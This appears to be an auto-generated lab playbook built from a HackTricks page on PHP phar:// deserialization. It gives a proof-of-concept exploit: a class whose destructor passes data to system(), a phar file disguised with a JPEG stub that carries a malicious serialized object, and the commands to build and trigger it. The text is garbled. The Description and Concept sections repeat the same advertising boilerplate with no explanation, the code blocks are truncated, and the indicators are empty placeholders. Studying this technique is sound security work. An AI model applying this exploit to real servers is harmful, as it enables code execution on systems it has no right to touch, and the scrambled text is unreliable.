# phar:// deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6F6FBC2F6E267E5D`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/file-inclusion/phar-deserialization.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/phar-deserialization.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

{% embed url="https://blog.ripstech.com/2018/new-php-exploitation-technique/" %} Bug bounty tip: sign up for Intigriti, a premium bug bounty platform created by hackers, for hackers! Join us at https://go.intigriti.com/hacktricks today, and start earning bounties up to $100,000! {% embed url="https://go.intigriti.com/hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the

## Concept

{% embed url="https://blog.ripstech.com/2018/new-php-exploitation-technique/" %} Bug bounty tip: sign up for Intigriti, a premium bug bounty platform created by hackers, for hackers! Join us at https://go.intigriti.com/hacktricks today, and start earning bounties up to $100,000! {% embed url="https://go.intigriti.com/hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the

## Objective

Reproduce the documented solution for phar:// deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
data = $data;
	}
	
	function __destruct() {
		system($this->data);
	}
}

filesize("phar://test.phar"); #The attacker can control this path
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```php
data = $data;
	}
	
	function __destruct() {
		system($this->data);
	}
}

// create new Phar
$phar = new Phar('test.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');
$phar->setStub("\xff\xd8\xff\n");

// add object of any class as meta data
$object = new AnyClass('whoami');
$phar->setMetadata($object);
$phar->stopBuffering();
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
php --define phar.readonly=0 create_phar.php
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
php vuln.php
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/file-inclusion/phar-deserialization.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/file-inclusion/phar-deserialization.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
